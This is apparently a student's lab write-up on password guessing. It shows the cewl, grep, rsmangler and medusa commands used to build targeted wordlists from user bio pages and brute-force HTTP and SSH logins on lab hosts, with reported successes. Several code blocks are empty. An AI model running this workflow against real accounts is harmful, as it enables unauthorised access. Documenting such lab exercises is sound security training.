## Introduction 

In this lab was focused on password guessing. The tools CEWL and rsmangler was used to generate a password list. Then the tool medusa was used to try brute force a web login and ssh. 


## CEWL to generate a password list 

CEWL is a tool which can generate a list of words from a given url. A list was generated for three users. The following command is the `cewl` commands used to pull text down from `10.0.5.21`. Notice the `-d 1` flag, this set the depth to 1 so that CEWL would only pull text from the specified page. The `-w` flag specifies the file in which the text will be outputted to. Finally the `-v` flag makes the output more verbose when running the command and is helpful for troubleshooting.

```
cewl -w joe-passwords-long.txt -d 1 -v http://10.0.5.21/bios/joe
cewl -w devin-passwords-long.txt -d 1 -v http://10.0.5.21/bios/devin  
cewl -w adam-passwords-long.txt -d 1 -v http://10.0.5.21/bios/adam
```
![tech-journal-cewl](https://user-images.githubusercontent.com/61421800/136079116-a8bfc383-1c99-4558-bef9-923bde1ea56a.PNG)


Now that the words were taken the list filtered to that only words beginning with a capital letter. This was because all the passwords were taken from proper nouns. The following grep commands was used.
```
cat joe-passwords-long.txt | grep -o '\<[A-Z][a-z]*\>' > joe-new-passwords.txt
cat devin-passwords-long.txt | grep -o '\<[A-Z][a-z]*\>' > devin-new-passwords.txt   
cat adam-passwords-long.txt | grep -o '\<[A-Z][a-z]*\>' > adam-passwords.txt
```

![tech-journal-grep](https://user-images.githubusercontent.com/61421800/136079350-405bced3-7fb2-4c09-968d-72f24ea89eab.PNG)


The file still has too many words in it. As I ideally only wanted 4-5 words to begin with. So then I manually removed words that I didn't think were going to be in the password. There were several non-proper nouns which I removed first, then I had to use my own judgment to choose words which I thought could be password bases. 


![techjournal-new-passwords](https://user-images.githubusercontent.com/61421800/136115925-e4ff24a1-dd3e-4c48-b8f5-1e3957f14b4f.PNG)

In the case for the `devin` account two files were created that included password lists. 

![devin-possible-passwords](https://user-images.githubusercontent.com/61421800/135736274-e0f853b2-d661-4cba-accd-40571d918de2.PNG)

## Rsmangler 

Rsmangler is a tool which can take a given string and mangles it up. For the purpose of password cracking mangling up passwords can add some simple complexity such as adding numbers and characters. Or even use leet speak to words. One important thing to note about `rsmangler` is that by default all options are enabled, and adding a flag disables the option. In the following rsmangler commands passwords were generated which were between 9 and 12 characters long. The `-x` flag specifies the maximum length of a password. While the `-m` flag specifies the minimum password length. Next I disabled generating all the possible permutations with the `--perms`, Next I disabled the option for doubling each word with `--double`. I also disabled reverse words from being generated with `--reverse`. Finally I disable the option for swapping the case of the word with `--swap`. 

Then mangle the passwords up with rsmangler
```
rsmangler --file joe-new-passwords.txt -x 12 -m 9 --perms --double --reverse --swap > joe-mangled-passwords.txt

rsmangler --file adam-passwords.txt -x 12 -m 9 --perms --double --reverse --swap > adam-mangled-passwords.txt 

rsmangler --file devin-new-passwords1.txt -x 12 -m 9 --perms --double --reverse --swap > devin-mangled-passwords1.txt  

rsmangler --file devin-new-passwords2.txt -x 12 -m 9 --perms --double --reverse --swap > devin-mangled-passwords2.txt  
```
Again since the devin file was split into two both files were mangled with `rsmangler`.



## Brute Password Guessing with Medusa 
Then I ran medusa to try crack the password with the command 
```
medusa -h 10.0.5.20 -u jeastman -P joe-mangled-passwords.txt -M http
```

![joe-password-correct](https://user-images.githubusercontent.com/61421800/135651892-776f5ceb-83f5-448c-8bcc-05994d31001a.PNG)

Medusa found the password for jeastman, and I was able to successfully log into 10.0.5.20 with jeastman.

Then I tried cracking  joe eastman's ssh with the following commands
```
medusa -h 10.0.5.20 -u joe.eastman -P joe-mangled-passwords.txt -M ssh 
```


## Brute forcing web interface vs ssh

### getting into devin's account

First grab the text off the page



![nano-devin-new-passwords](https://user-images.githubusercontent.com/61421800/135736025-b00a1a57-387a-4d57-ba36-2f6c9e3e7f16.PNG)


The file had too many possible passwords so then it was broken into two files


Then the files were both mangled 
```
```

![devin-passwords-rsmangler](https://user-images.githubusercontent.com/61421800/135736180-a8e86df1-b8ad-4f03-9cfa-d181b09afc53.PNG)
```

```
Finally medusa was used to try get into devin's account. The first passwords didn't work, but the second batch did find the password

![devin-password-success](https://user-images.githubusercontent.com/61421800/135736221-2e46038e-513d-4ebb-b574-c82748440b95.PNG)

The account was also used to login to the web interface as well
 
![devin-correct](https://user-images.githubusercontent.com/61421800/135736288-3a4e6d80-af2b-4190-9b41-433b528a6501.PNG)

### getting into adam's account 

Again the file was downloaded and then parsed
```

```
The adam password list was trimmed further manually to remove several words and the final file looked like the following

![adam-nano](https://user-images.githubusercontent.com/61421800/135735392-13308912-5f70-4ea2-b5d3-a2617c99dd86.PNG)

Next the passwords were mangled and 
```
medusa -h 10.0.5.20 -u agoldstien -P adam-mangled-passwords.txt -M http 
```

![adam-success-http](https://user-images.githubusercontent.com/61421800/135735107-14d29505-fd18-4864-bc30-058528aee740.PNG)


## Cracking SSH

### Devin ssh cracking

![devin-ssh-nano](https://user-images.githubusercontent.com/61421800/135737871-86f9fc96-7a69-4c72-8b20-1a37b2aaefbf.PNG)

the passwords were then mangled
```
rsmangler --file devin-ssh-passwords.txt -x 12 -m 9 --perms --double --reverse --swap > devin-ssh-mangled-passwords.txt
```

then medusa was used to try crack the ssh password
```
medusa -h 10.0.5.20 -u devin.paden -P devin-ssh-mangled-passwords.txt -M ssh   
```
![devin-ssh-nano-and-rsmangler](https://user-images.githubusercontent.com/61421800/135738265-75af12b9-d3e7-40eb-b7a7-089d72f7a053.PNG)
![devin-ssh-success](https://user-images.githubusercontent.com/61421800/135738422-8e0c6b93-d8c9-4b56-94c2-8e87877a2b59.PNG)



### joe ssh cracking

![joe-ssh-cat-rsmangler](https://user-images.githubusercontent.com/61421800/135738867-59467c21-5f99-4890-a70c-627e14b5728f.PNG)
![joe-ssh-success](https://user-images.githubusercontent.com/61421800/135762126-8fb9548e-f852-41da-a5c1-4503bb9953a1.PNG)


### devin ssh cracking 

![devin-ssh-nano-and-rsmangler](https://user-images.githubusercontent.com/61421800/135761851-3efc33a4-8da3-4297-9be0-a95f2513bee4.PNG)
![devin-ssh-success](https://user-images.githubusercontent.com/61421800/135761850-f6514e28-115a-4eb8-9319-8e562432b173.PNG)

### duane ssh cracking 

![duane-ssh](https://user-images.githubusercontent.com/61421800/135772897-5501a1d5-1911-46b5-91be-04b9645707a3.PNG)

![duane-ssh-success](https://user-images.githubusercontent.com/61421800/135772810-67900bf7-f563-4180-82e2-042fbdb7286a.PNG)


## Jim Hoag web password guessing

![jim-passwords-info](https://user-images.githubusercontent.com/61421800/135772956-a8c57232-a32f-4432-8e51-9cf2d4241d68.PNG)

![jim-success](https://user-images.githubusercontent.com/61421800/135772811-6d43e90b-a7f0-41f5-abb2-390e38153581.PNG)



## Reflection

Again it was very annoying when everyone was trying to brute force the ssh as there could only be so many ssh connections to the machine at once, and I had to wait until after lab 

